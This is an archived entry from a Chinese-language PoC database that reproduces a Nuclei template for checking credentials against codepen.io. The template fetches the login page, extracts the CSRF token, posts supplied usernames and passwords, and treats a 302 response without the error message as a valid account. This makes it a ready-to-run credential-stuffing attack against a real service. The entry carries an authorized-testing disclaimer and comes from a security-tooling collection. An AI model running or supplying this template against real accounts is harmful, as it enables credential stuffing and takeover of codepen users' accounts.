---
title: 'codepen-login-check: codepen.io Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: codepen.io
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/codepen-login-check.yaml
biupoc_url: https://poc.biu.life/ti/btwG8LUhk84YfVd0tMsJspK8h-tKJxoVm8qqJn1aX9hLzvt3gPJn9lGFuG48RCMQzX7rrPh83-Hp_w
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei-templates/issues/7930
- https://codepen.io/login
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/codepen-login-check.yaml
---

# codepen-login-check: codepen.io Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/btwG8LUhk84YfVd0tMsJspK8h-tKJxoVm8qqJn1aX9hLzvt3gPJn9lGFuG48RCMQzX7rrPh83-Hp_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：codepen.io
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid codepen account.

## PoC

```yaml
id: codepen-login-check

info:
  name: codepen.io Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid codepen account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 2
  tags: creds-stuffing,login-check,cloud,codepen,vuln

self-contained: true

flow: |
  if (template["username"] && template["password"]) {
    http();
  }

http:
  - raw:
      - |
        GET https://codepen.io/login HTTP/1.1
        Host: codepen.io
      - |
        POST https://codepen.io/login/login HTTP/1.1
        Host: codepen.io
        Content-Type: application/x-www-form-urlencoded
        X-CSRF-Token: {{token}}

        authenticity_token={{token}}&email={{username}}&password={{password}}&login-type=fullpage

    extractors:
      - type: dsl
        dsl:
          - username
          - password

      - type: xpath
        part: body
        xpath:
          - '//input[@name="authenticity_token"]/@value'
        name: token
        internal: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        negative: true
        words:
          - 'The username or password you entered is incorrect, please try again.'

      - type: status
        status:
          - 302
# digest: 4a0a004730450221008951224ce3baa74b65021a45bdac7ef508796fddc9b70af1ab98f19a9654a1a6022023b9392b6b1d9c78586c877a889401e59658af3599c0b6c0fdea762659d60ddc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_codepen-login-check-codepen-io-login-check.yaml`](../../pocs/2025/2025_codepen-login-check-codepen-io-login-check.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei-templates/issues/7930
- https://codepen.io/login
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/codepen-login-check.yaml
